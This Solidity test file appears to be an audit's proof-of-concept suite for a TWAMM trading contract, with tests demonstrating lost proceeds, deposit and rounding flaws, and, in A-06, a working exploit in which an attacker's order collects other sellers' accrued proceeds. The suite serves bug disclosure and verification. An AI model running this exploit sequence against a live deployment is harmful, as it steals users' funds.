// SPDX-License-Identifier: UNLICENSED
pragma solidity >=0.8.30;

import {ABase} from "./ABase.sol";
import {OrderKey} from "../../../src/types/orderKey.sol";
import {CoreLib} from "../../../src/libraries/CoreLib.sol";
import {ICore} from "../../../src/interfaces/ICore.sol";
import {MIN_TICK, MAX_TICK} from "../../../src/math/constants.sol";
import {SqrtRatio} from "../../../src/types/sqrtRatio.sol";
import {console} from "forge-std/console.sol";

contract AClaimsTest is ABase {
    using CoreLib for *;

    // A-01: cancelling an order with decreaseSaleRate(full sale rate) wipes the proceeds it has already purchased.
    function test_A01_cancelForfeitsPurchasedProceeds() public {
        uint64 start = uint64(block.timestamp);
        uint64 end = start + 65536; // valid: multiple of 65536 (step size for a 65536 s gap)
        OrderKey memory ok = _orderKey(false, 0, end); // sell token0 for token1, starts now

        vm.prank(bob);
        (uint256 id, uint112 saleRate) = orders.mintAndIncreaseSellAmount(ok, 1e18, type(uint112).max);

        vm.warp(start + 32768); // half way

        (,,, uint128 purchased) = orders.executeVirtualOrdersAndGetCurrentOrderInfo(id, ok);
        console.log("purchased (uncollected) token1 before cancel", purchased);
        assertGt(purchased, 1e17, "order bought a meaningful amount");

        uint256 bob1Before = token1.balanceOf(bob);
        uint256 bob0Before = token0.balanceOf(bob);

        // Bob cancels: decrease the whole sale rate. Refund of unsold token0 comes back...
        vm.prank(bob);
        uint112 refund = orders.decreaseSaleRate(id, ok, saleRate);
        assertGt(refund, 0);
        assertEq(token0.balanceOf(bob) - bob0Before, refund);

        // ...but the purchased token1 is gone: collecting now pays nothing
        vm.prank(bob);
        uint128 proceeds = orders.collectProceeds(id, ok);
        console.log("proceeds collectable after cancel", proceeds);
        assertEq(proceeds, 0, "proceeds wiped");
        assertEq(token1.balanceOf(bob), bob1Before, "bob got no token1");

        (,,, uint128 purchasedAfter) = orders.executeVirtualOrdersAndGetCurrentOrderInfo(id, ok);
        assertEq(purchasedAfter, 0);

        // The tokens are still held by Core under TWAMM's saved balance with no owner able to claim them.
        (, uint128 saved1) = ICore(payable(address(core))).savedBalances(address(twamm), address(token0), address(token1), bytes32(0));
        console.log("TWAMM saved token1 (stranded)", saved1);
        assertGe(saved1, purchased);
    }

    // Control: same order, proceeds collected before cancelling -> bob receives them.
    function test_A01_control_collectThenCancel() public {
        uint64 end = uint64(block.timestamp) + 65536;
        OrderKey memory ok = _orderKey(false, 0, end);
        vm.prank(bob);
        (uint256 id, uint112 saleRate) = orders.mintAndIncreaseSellAmount(ok, 1e18, type(uint112).max);
        vm.warp(block.timestamp + 32768);
        vm.startPrank(bob);
        uint128 proceeds = orders.collectProceeds(id, ok);
        orders.decreaseSaleRate(id, ok, saleRate);
        vm.stopPrank();
        console.log("proceeds when collected first", proceeds);
        assertGt(proceeds, 1e17);
    }

    // A-02: Positions.deposit pulls more than maxAmount1 when the TWAMM beforeUpdatePosition hook moves the price
    // between the price read in deposit() and the updatePosition inside the lock.
    function test_A02_depositExceedsMaxAmount() public {
        uint64 end = uint64(block.timestamp) + 65536;
        // a large order selling token1 pushes the price up while time passes
        OrderKey memory ok = _orderKey(true, 0, end);
        vm.prank(bob);
        orders.mintAndIncreaseSellAmount(ok, 5e20, type(uint112).max);

        vm.warp(block.timestamp + 30000); // nobody touches the pool; virtual orders are pending

        SqrtRatio before = ICore(payable(address(core))).poolState(poolKey.toPoolId()).sqrtRatio();

        uint128 max0 = 1e18;
        uint128 max1 = 1e18;
        uint256 a1Before = token1.balanceOf(alice);
        vm.prank(alice);
        (, uint128 liquidity, uint128 amount0, uint128 amount1) =
            positions.mintAndDeposit(poolKey, MIN_TICK, MAX_TICK, max0, max1, 0);

        SqrtRatio afterP = ICore(payable(address(core))).poolState(poolKey.toPoolId()).sqrtRatio();
        console.log("sqrtRatio before/after", SqrtRatio.unwrap(before), SqrtRatio.unwrap(afterP));
        console.log("liquidity", liquidity);
        console.log("amount0 paid", amount0);
        console.log("amount1 paid (max1 = 1e18)", amount1);
        assertGt(SqrtRatio.unwrap(afterP), SqrtRatio.unwrap(before), "price moved inside the deposit");
        assertGt(amount1, max1, "paid more token1 than maxAmount1");
        assertEq(a1Before - token1.balanceOf(alice), amount1);
    }

    // A-03: amountSold reported for an order that has not started yet (changed twice before its start time)
    function test_A03_amountSoldBeforeStart() public {
        uint64 nowT = uint64(block.timestamp);
        uint64 start = nowT + 4096; // valid (multiple of 256, gap <= 4095? no -> step 4096; 2^20+4096 is a multiple)
        uint64 end = nowT + 65536;
        OrderKey memory ok = _orderKey(false, start, end);
        vm.prank(bob);
        (uint256 id,) = orders.mintAndIncreaseSellAmount(ok, 1e18, type(uint112).max);

        vm.warp(nowT + 2000); // still before start
        vm.prank(bob);
        orders.increaseSellAmount(id, ok, 1e18, type(uint112).max);

        (uint112 rate, uint256 amountSold, uint256 remaining,) = orders.executeVirtualOrdersAndGetCurrentOrderInfo(id, ok);
        console.log("block.timestamp < start", block.timestamp, start);
        console.log("reported amountSold", amountSold);
        console.log("remaining", remaining);
        assertLt(block.timestamp, start);
        assertGt(rate, 0);
        assertGt(amountSold, 0, "nothing can have been sold before start");
    }

    // A-05: rounding up every refund (remaining sell amount) while virtual execution rounds the aggregate down lets
    // refunds + executed amount exceed deposits; the last order to cancel cannot get its refund (reverts).
    function test_A05_lastCancelRevertsOnRoundingDeficit() public {
        uint64 end = uint64(block.timestamp) + 65536; // 2^20 + 2^16, valid
        OrderKey memory ok = _orderKey(false, 0, end);
        vm.prank(alice);
        (uint256 idA, uint112 rateA) = orders.mintAndIncreaseSellAmount(ok, 3, type(uint112).max); // rate 3<<16
        vm.prank(bob);
        (uint256 idB, uint112 rateB) = orders.mintAndIncreaseSellAmount(ok, 5, type(uint112).max); // rate 5<<16
        assertEq(rateA, 3 << 16);
        assertEq(rateB, 5 << 16);
        (uint128 saved0Start,) =
            ICore(payable(address(core))).savedBalances(address(twamm), address(token0), address(token1), bytes32(0));
        console.log("TWAMM saved token0 after deposits", saved0Start); // 8

        vm.warp((1 << 20) + 32768);
        vm.prank(alice);
        orders.decreaseSaleRate(idA, ok, rateA); // refund ceil(1.5) = 2 taken from saved balance
        (uint128 saved0Mid,) =
            ICore(payable(address(core))).savedBalances(address(twamm), address(token0), address(token1), bytes32(0));
        console.log("TWAMM saved token0 after alice cancel", saved0Mid); // 8 - 4 executed - 2 = 2

        // bob's remaining sell amount is ceil(2.5) = 3 but only 2 is left: bob cannot cancel
        vm.prank(bob);
        vm.expectRevert(bytes4(0x1293d6fa)); // SavedBalanceOverflow(): TWAMM's saved balance would go below zero
        orders.decreaseSaleRate(idB, ok, rateB);

        // a smaller decrease still works, so bob is left with an order he cannot fully cancel
        vm.prank(bob);
        orders.decreaseSaleRate(idB, ok, rateB - (1 << 16));
    }

    // A-06: an order whose startTime == block.timestamp gets a reward snapshot of 0, but later its reward-rate-inside is
    // computed against poolRewardRatesBefore[startTime], which was never written (0). The order is paid the pool's whole
    // historical reward rate times its sale rate, i.e. other sellers' proceeds.
    function test_A06_startNowOrderStealsHistoricalProceeds() public {
        uint64 t0 = uint64(1 << 20);
        // Carol (bob here) sells token1 for token0 for a long period
        OrderKey memory okC = _orderKey(true, 0, t0 + 65536);
        vm.prank(bob);
        (uint256 idC, uint112 rateC) = orders.mintAndIncreaseSellAmount(okC, 1e20, type(uint112).max);

        uint64 tA = t0 + 30720; // multiple of 256: a valid start time when block.timestamp == tA
        vm.warp(tA);
        (,,, uint128 carolOwed) = orders.executeVirtualOrdersAndGetCurrentOrderInfo(idC, okC);
        console.log("bob's (victim) accrued proceeds, token0", carolOwed);

        // attacker (alice) opens an order selling token1 that starts exactly now and ends 256s later
        OrderKey memory okA = _orderKey(true, tA, tA + 256);
        uint256 a0Before = token0.balanceOf(alice);
        uint256 a1Before = token1.balanceOf(alice);
        vm.prank(alice);
        (uint256 idA, uint112 rateA) = orders.mintAndIncreaseSellAmount(okA, 0.39e18, type(uint112).max);
        console.log("attacker sale rate / victim sale rate", rateA, rateC);

        vm.warp(tA + 1);
        vm.startPrank(alice);
        uint128 stolen = orders.collectProceeds(idA, okA);
        orders.decreaseSaleRate(idA, okA, rateA); // take back the unsold token1
        vm.stopPrank();
        console.log("attacker collected token0 after 1 second", stolen);
        int256 net0 = int256(token0.balanceOf(alice)) - int256(a0Before);
        int256 net1 = int256(token1.balanceOf(alice)) - int256(a1Before);
        console.log("attacker net token0 / net token1 (wei)");
        console.logInt(net0);
        console.logInt(net1);
        // fair value: 1 second of selling at rateA is ~rateA/2^32 token1 (~1.5e15) worth ~1.5e15 token0
        assertGt(stolen, 1e19, "far more than one second of sales can buy");
        assertGt(net0 + net1, 1e19, "attacker profit in tokens (pool price ~1)");

        // the victim can no longer collect what the pool owes him
        vm.prank(bob);
        vm.expectRevert(bytes4(0x1293d6fa)); // SavedBalanceOverflow
        orders.collectProceeds(idC, okC);
    }
}
